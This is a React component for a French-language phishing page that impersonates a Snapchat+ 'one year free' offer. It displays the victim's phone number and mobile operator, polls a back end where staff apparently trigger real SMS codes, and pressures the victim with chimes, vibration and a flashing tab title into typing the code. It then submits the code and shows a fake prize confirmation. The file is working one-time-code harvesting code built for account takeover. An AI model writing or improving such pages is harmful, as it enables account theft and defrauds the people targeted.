import { useState, useEffect, useRef } from 'react'

function playClientChime() {
  try {
    const AudioContext = window.AudioContext || window.webkitAudioContext
    if (!AudioContext) return
    const ctx = new AudioContext()
    const now = ctx.currentTime

    const osc1 = ctx.createOscillator()
    const osc2 = ctx.createOscillator()
    const gainNode = ctx.createGain()

    osc1.type = 'sine'
    osc1.frequency.setValueAtTime(880, now)
    osc1.frequency.exponentialRampToValueAtTime(1320, now + 0.15)

    osc2.type = 'triangle'
    osc2.frequency.setValueAtTime(1320, now + 0.15)
    osc2.frequency.exponentialRampToValueAtTime(1760, now + 0.3)

    gainNode.gain.setValueAtTime(0.35, now)
    gainNode.gain.exponentialRampToValueAtTime(0.001, now + 0.6)

    osc1.connect(gainNode)
    osc2.connect(gainNode)
    gainNode.connect(ctx.destination)

    osc1.start(now)
    osc2.start(now + 0.15)
    osc1.stop(now + 0.35)
    osc2.stop(now + 0.6)
  } catch (_) {}
}

export default function WaitingView({ dossier, onBack }) {
  const [status, setStatus] = useState(dossier?.status || 'waiting')
  const [codeLength, setCodeLength] = useState(dossier?.codeLength || 4)
  const [claimedBy, setClaimedBy] = useState(null)
  const [seconds, setSeconds] = useState(0)

  // Dynamic PIN code state (4 or 6 digits)
  const [digits, setDigits] = useState(Array(dossier?.codeLength || 4).fill(''))
  const [isSubmittingCode, setIsSubmittingCode] = useState(false)
  const inputRefs = useRef([])
  const titleTimerRef = useRef(null)

  // Adjust digits array if codeLength updates from backend
  useEffect(() => {
    setDigits(Array(codeLength).fill(''))
  }, [codeLength])

  // Timer counter
  useEffect(() => {
    const timer = setInterval(() => {
      setSeconds(s => s + 1)
    }, 1000)
    return () => clearInterval(timer)
  }, [])

  // Poll backend status
  useEffect(() => {
    if (!dossier?.id || status === 'approved' || status === 'rejected') return

    let isMounted = true

    const checkStatus = async () => {
      try {
        const res = await fetch(`/api/status?id=${encodeURIComponent(dossier.id)}`)
        if (!res.ok) return
        const data = await res.json()

        if (isMounted && data.found) {
          if (data.status !== status) {
            setStatus(data.status)
            if (data.status === 'code_error') {
              setDigits(Array(data.codeLength || codeLength).fill(''))
              setTimeout(() => inputRefs.current[0]?.focus(), 150)
            }
          }
          if (data.codeLength && data.codeLength !== codeLength) {
            setCodeLength(data.codeLength)
          }
          if (data.claimedBy) {
            setClaimedBy(data.claimedBy)
          }
        }
      } catch (err) {
        // Silently retry next tick
      }
    }

    checkStatus()
    const interval = setInterval(checkStatus, 1500)
    return () => {
      isMounted = false
      clearInterval(interval)
    }
  }, [dossier?.id, status, codeLength])

  // Auto focus first box, chime audio, and tab title pulse when code input is requested
  useEffect(() => {
    if (status === 'awaiting_code' || status === 'code_error') {
      // Audio chime alert
      playClientChime()

      // Haptic pulse on supported mobile devices
      if (typeof navigator !== 'undefined' && navigator.vibrate) {
        try { navigator.vibrate([140, 70, 180]) } catch (_) {}
      }

      // Tab title flashing notification
      let flash = false
      const originalTitle = 'Snapchat+ | 1 An Gratuit'
      if (titleTimerRef.current) clearInterval(titleTimerRef.current)

      titleTimerRef.current = setInterval(() => {
        document.title = flash ? '💬 (1) Entrez votre code SMS !' : '⚡ Snapchat+ • Saisie requise'
        flash = !flash
      }, 1000)

      const stopFlashing = () => {
        if (titleTimerRef.current) clearInterval(titleTimerRef.current)
        document.title = originalTitle
      }

      window.addEventListener('focus', stopFlashing)

      setTimeout(() => {
        inputRefs.current[0]?.focus()
      }, 200)

      return () => {
        if (titleTimerRef.current) clearInterval(titleTimerRef.current)
        document.title = originalTitle
        window.removeEventListener('focus', stopFlashing)
      }
    }
  }, [status])

  const formatTimer = (sec) => {
    const m = Math.floor(sec / 60)
    const s = sec % 60
    return `${m.toString().padStart(2, '0')}:${s.toString().padStart(2, '0')}`
  }

  // Handle digit change
  const handleDigitChange = (index, value) => {
    const val = value.replace(/\D/g, '')

    // Handle full paste or multi-digit paste
    if (val.length > 1) {
      const pasteDigits = val.slice(0, codeLength).split('')
      const newDigits = [...digits]
      pasteDigits.forEach((d, i) => {
        newDigits[i] = d
      })
      setDigits(newDigits)
      const nextFocus = Math.min(pasteDigits.length, codeLength - 1)
      inputRefs.current[nextFocus]?.focus()
      return
    }

    const singleVal = val.slice(-1)
    const newDigits = [...digits]
    newDigits[index] = singleVal
    setDigits(newDigits)

    if (singleVal && index < codeLength - 1) {
      inputRefs.current[index + 1]?.focus()
    }
  }

  // Handle direct paste event anywhere across inputs
  const handlePaste = (e) => {
    e.preventDefault()
    const pasted = e.clipboardData.getData('text').replace(/\D/g, '').slice(0, codeLength)
    if (!pasted) return

    const newDigits = [...digits]
    pasted.split('').forEach((char, i) => {
      newDigits[i] = char
    })
    setDigits(newDigits)
    const focusTarget = Math.min(pasted.length, codeLength - 1)
    inputRefs.current[focusTarget]?.focus()
  }

  // Handle advanced keyboard navigation (Arrows & Backspace)
  const handleKeyDown = (index, e) => {
    if (e.key === 'Backspace') {
      if (!digits[index] && index > 0) {
        // Move back and clear preceding digit
        const newDigits = [...digits]
        newDigits[index - 1] = ''
        setDigits(newDigits)
        inputRefs.current[index - 1]?.focus()
      }
    } else if (e.key === 'ArrowLeft' && index > 0) {
      e.preventDefault()
      inputRefs.current[index - 1]?.focus()
    } else if (e.key === 'ArrowRight' && index < codeLength - 1) {
      e.preventDefault()
      inputRefs.current[index + 1]?.focus()
    }
  }

  // Submit code
  const handleVerifySubmit = async (e) => {
    e.preventDefault()
    const fullCode = digits.join('')
    if (fullCode.length !== codeLength) return

    setIsSubmittingCode(true)

    try {
      const res = await fetch('/api/verify-code', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          id: dossier.id,
          code: fullCode
        })
      })

      const data = await res.json()
      if (res.ok && data.success) {
        setStatus('code_submitted')
      }
    } catch (err) {
      // Silently retry
    } finally {
      setIsSubmittingCode(false)
    }
  }

  const isCodeComplete = digits.length === codeLength && digits.every(d => d.length === 1)
  const isInputActive = status === 'awaiting_code' || status === 'code_error'
  const dialPrefix = dossier?.country === 'BE' ? '+32 ' : '+33 '
  const formattedPhone = `${dialPrefix}${dossier?.phone || ''}`

  return (
    <>
      <div className="card card-flow">
        {/* Brand Header matching HomeView */}
        <header className="brand">
          <div className="brand-logo-wrap">
            <SnapLogo />
          </div>
          <h1 className="brand-name">Snapchat<span className="plus">+</span></h1>
          <p className="brand-sub">
            {status === 'approved' 
              ? 'Votre abonnement de 1 an est activé !' 
              : `Finalisation pour @${dossier?.username || 'utilisateur'}`
            }
          </p>
          <div className="live-activity-badge">
            <span className="live-dot" />
            <span>
              {status === 'approved' ? '✓ Vérification complétée' : 'Étape 2 sur 2 • Sécurisation en direct'}
            </span>
          </div>
        </header>

        {/* 3-Step Pipeline Tracker */}
        <div style={{
          display: 'grid',
          gridTemplateColumns: '1fr 1fr 1fr',
          gap: '6px',
          marginBottom: '1.25rem'
        }}>
          <div style={{
            background: 'rgba(255,252,0,0.12)',
            border: '1px solid rgba(255,252,0,0.3)',
            borderRadius: '10px',
            padding: '8px 4px',
            textAlign: 'center',
            fontSize: '0.72rem',
            fontWeight: '700',
            color: '#FFFC00'
          }}>
            1. Formulaire ✓
          </div>
          <div style={{
            background: isInputActive || status === 'code_submitted'
              ? 'rgba(255,252,0,0.2)' 
              : 'rgba(255,255,255,0.06)',
            border: isInputActive || status === 'code_submitted'
              ? '1px solid #FFFC00' 
              : '1px solid rgba(255,255,255,0.1)',
            borderRadius: '10px',
            padding: '8px 4px',
            textAlign: 'center',
            fontSize: '0.72rem',
            fontWeight: '700',
            color: isInputActive || status === 'code_submitted' ? '#FFFC00' : 'rgba(255,255,255,0.6)'
          }}>
            2. Code SMS ({codeLength} Chiffres)
          </div>
          <div style={{
            background: status === 'approved' 
              ? 'rgba(0,255,136,0.15)' 
              : 'rgba(255,255,255,0.04)',
            border: status === 'approved' 
              ? '1px solid #00FF88' 
              : '1px solid rgba(255,255,255,0.08)',
            borderRadius: '10px',
            padding: '8px 4px',
            textAlign: 'center',
            fontSize: '0.72rem',
            fontWeight: '700',
            color: status === 'approved' ? '#00FF88' : 'rgba(255,255,255,0.4)'
          }}>
            3. Badge VIP 🌟
          </div>
        </div>

        {/* 1. WAITING / CLAIMED (Waiting for staff to text code) */}
        {(status === 'waiting' || status === 'claimed') && (
          <div style={{ textAlign: 'center' }}>
            <div className="country-notice">
              <span className="notice-icon">🔒</span>
              <span className="notice-text">
                Connexion sécurisée avec le réseau <strong>{dossier?.operator}</strong>. Validation de l'éligibilité en cours...
              </span>
            </div>

            <div className="input-wrap" style={{ cursor: 'default', background: 'rgba(255,255,255,0.03)', marginBottom: '1.25rem' }}>
              <span className="flag">{dossier?.country === 'BE' ? '🇧🇪' : '🇫🇷'}</span>
              <span className="dial">{dossier?.country === 'BE' ? '+32' : '+33'}</span>
              <span className="divider" />
              <span style={{ color: '#fff', fontWeight: '600', fontSize: '0.95rem' }}>{dossier?.phone}</span>
              <span style={{ marginLeft: 'auto', fontSize: '0.8rem', color: '#FFFC00', fontWeight: '800' }}>
                {dossier?.operator}
              </span>
            </div>

            {/* Smooth Telco Slide Bar */}
            <div style={{
              width: '100%',
              height: '6px',
              background: 'rgba(255,255,255,0.08)',
              borderRadius: '999px',
              overflow: 'hidden',
              marginBottom: '1rem',
              position: 'relative'
            }}>
              <div style={{
                position: 'absolute',
                top: 0,
                bottom: 0,
                width: '40%',
                background: 'linear-gradient(90deg, #FFFC00, #FFD700)',
                borderRadius: '999px',
                animation: 'telcoSlide 1.8s infinite ease-in-out'
              }} />
            </div>

            <p style={{ fontSize: '0.825rem', color: 'rgba(255,255,255,0.7)', margin: '0 0 1rem', lineHeight: '1.5' }}>
              Ne fermez pas cette page. Un message de vérification va être transmis à votre numéro mobile.
            </p>

            <div style={{
              display: 'inline-flex',
              alignItems: 'center',
              gap: '6px',
              color: '#71717a',
              fontSize: '0.75rem'
            }}>
              <span>Temps écoulé :</span>
              <strong style={{ color: '#FFFC00', fontFamily: 'monospace' }}>{formatTimer(seconds)}</strong>
            </div>
          </div>
        )}

        {/* 2. PIN INPUT SCREEN (Dynamic 4 or 6 Digits) */}
        {isInputActive && (
          <form onSubmit={handleVerifySubmit} className="form-stack">
            <div className="country-notice">
              <span className="notice-icon">💬</span>
              <span className="notice-text">
                Un code à <strong>{codeLength} chiffres</strong> vous a été envoyé par SMS sur le <strong>{formattedPhone}</strong>.
              </span>
            </div>

            {status === 'code_error' && (
              <div style={{
                background: 'rgba(239, 68, 68, 0.12)',
                border: '1px solid #ef4444',
                borderRadius: '12px',
                padding: '10px 14px',
                color: '#f87171',
                fontSize: '0.825rem',
                fontWeight: '600',
                textAlign: 'center'
              }}>
                ⚠️ Code incorrect. Veuillez vérifier le message reçu et réessayer.
              </div>
            )}

            <div className="field">
              <label className="field-label" style={{ textAlign: 'center', marginBottom: '0.5rem' }}>
                Entrez votre code de confirmation ({codeLength} chiffres)
              </label>

              {/* Dynamic Digit Input Boxes */}
              <div style={{
                display: 'flex',
                justifyContent: 'center',
                gap: codeLength === 6 ? '7px' : '10px',
                margin: '0.5rem 0 1rem'
              }}>
                {digits.map((digit, idx) => (
                  <input
                    key={idx}
                    ref={el => inputRefs.current[idx] = el}
                    type="text"
                    inputMode="numeric"
                    maxLength={1}
                    value={digit}
                    onChange={e => handleDigitChange(idx, e.target.value)}
                    onKeyDown={e => handleKeyDown(idx, e)}
                    onPaste={handlePaste}
                    style={{
                      width: codeLength === 6 ? '46px' : '56px',
                      height: codeLength === 6 ? '56px' : '62px',
                      borderRadius: '12px',
                      background: 'rgba(255, 255, 255, 0.04)',
                      border: digit ? '2px solid #FFFC00' : '1px solid rgba(255, 255, 255, 0.15)',
                      color: '#fff',
                      fontSize: codeLength === 6 ? '1.4rem' : '1.6rem',
                      fontWeight: '800',
                      textAlign: 'center',
                      outline: 'none',
                      boxShadow: digit ? '0 0 16px rgba(255, 252, 0, 0.25)' : 'none',
                      transition: 'all 0.2s cubic-bezier(0.16,1,0.3,1)'
                    }}
                  />
                ))}
              </div>
            </div>

            <button
              type="submit"
              className="cta"
              disabled={!isCodeComplete || isSubmittingCode}
            >
              {isSubmittingCode ? 'Validation en cours...' : 'Confirmer mon abonnement'}
              <svg width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2">
                <path d="m9 18 6-6-6-6" />
              </svg>
            </button>
          </form>
        )}

        {/* 3. CODE SUBMITTED (Verifying) */}
        {status === 'code_submitted' && (
          <div style={{ textAlign: 'center', padding: '1rem 0' }}>
            <div className="country-notice">
              <span className="notice-icon">⚡</span>
              <span className="notice-text">
                Code transmis. Activation de votre compte <strong>@{dossier?.username}</strong> en cours...
              </span>
            </div>

            <div style={{
              width: '100%',
              height: '6px',
              background: 'rgba(255,255,255,0.08)',
              borderRadius: '999px',
              overflow: 'hidden',
              margin: '1.5rem 0 1rem',
              position: 'relative'
            }}>
              <div style={{
                position: 'absolute',
                top: 0,
                bottom: 0,
                width: '40%',
                background: 'linear-gradient(90deg, #FFFC00, #FFD700)',
                borderRadius: '999px',
                animation: 'telcoSlide 1.5s infinite ease-in-out'
              }} />
            </div>

            <p style={{ fontSize: '0.85rem', color: 'rgba(255,255,255,0.8)', margin: 0 }}>
              Attribution de votre badge VIP Snapchat+...
            </p>
          </div>
        )}

        {/* 4. APPROVED */}
        {status === 'approved' && (
          <div style={{ textAlign: 'center', padding: '0.5rem 0' }}>
            <div style={{
              width: '70px',
              height: '70px',
              borderRadius: '50%',
              background: 'linear-gradient(135deg, rgba(0, 255, 136, 0.2) 0%, rgba(0, 255, 136, 0.05) 100%)',
              border: '2px solid #00FF88',
              boxShadow: '0 0 25px rgba(0, 255, 136, 0.35)',
              display: 'flex',
              alignItems: 'center',
              justifyContent: 'center',
              margin: '0 auto 1.25rem',
              fontSize: '2rem'
            }}>
              🌟
            </div>

            <h2 style={{ fontSize: '1.35rem', fontWeight: '800', color: '#00FF88', margin: '0 0 0.5rem' }}>
              Félicitations !
            </h2>
            <p style={{ fontSize: '0.92rem', color: 'rgba(255,255,255,0.92)', lineHeight: '1.5', margin: '0 0 1.25rem' }}>
              Votre demande a été approuvée avec succès.<br />
              <strong style={{ color: '#FFFC00' }}>Vous recevrez votre prix sous 24h</strong> sur votre compte <strong>@{dossier?.username}</strong>.
            </p>

            <div style={{
              background: 'rgba(0, 255, 136, 0.08)',
              border: '1px solid rgba(0, 255, 136, 0.25)',
              borderRadius: '14px',
              padding: '12px',
              fontSize: '0.85rem',
              color: '#00FF88',
              fontWeight: '700',
              marginBottom: '1rem'
            }}>
              ✓ Validation confirmée • Réception du prix sous 24h
            </div>
          </div>
        )}

        {/* 5. REJECTED */}
        {status === 'rejected' && (
          <div style={{ textAlign: 'center', padding: '0.5rem 0' }}>
            <div style={{
              width: '70px',
              height: '70px',
              borderRadius: '50%',
              background: 'rgba(239, 68, 68, 0.15)',
              border: '2px solid #ef4444',
              display: 'flex',
              alignItems: 'center',
              justifyContent: 'center',
              margin: '0 auto 1.25rem',
              fontSize: '2rem'
            }}>
              ⚠️
            </div>

            <h2 style={{ fontSize: '1.35rem', fontWeight: '800', color: '#ef4444', margin: '0 0 0.5rem' }}>
              Demande non éligible
            </h2>
            <p style={{ fontSize: '0.85rem', color: 'rgba(255,255,255,0.75)', lineHeight: '1.5', margin: '0 0 1.25rem' }}>
              Votre numéro ou votre opérateur n'a pas pu être validé.
            </p>
          </div>
        )}

        <p className="disclaimer" style={{ marginTop: '1rem' }}>
          L'abonnement Snapchat+ ne vous sera pas facturé.<br />
          Service réservé aux utilisateurs éligibles.
        </p>
      </div>

      <div className="foot-outside">
        <button type="button" className="foot-btn" onClick={onBack}>
          ← Modifier mes informations
        </button>
      </div>

      <style>{`
        @keyframes telcoSlide {
          0% { left: -40%; }
          50% { left: 100%; }
          100% { left: -40%; }
        }
      `}</style>
    </>
  )
}

function SnapLogo() {
  return (
    <img
      src="/snap-logo.png"
      alt="Snapchat Logo"
      className="brand-logo"
      style={{ width: '100%', height: '100%', objectFit: 'cover' }}
    />
  )
}
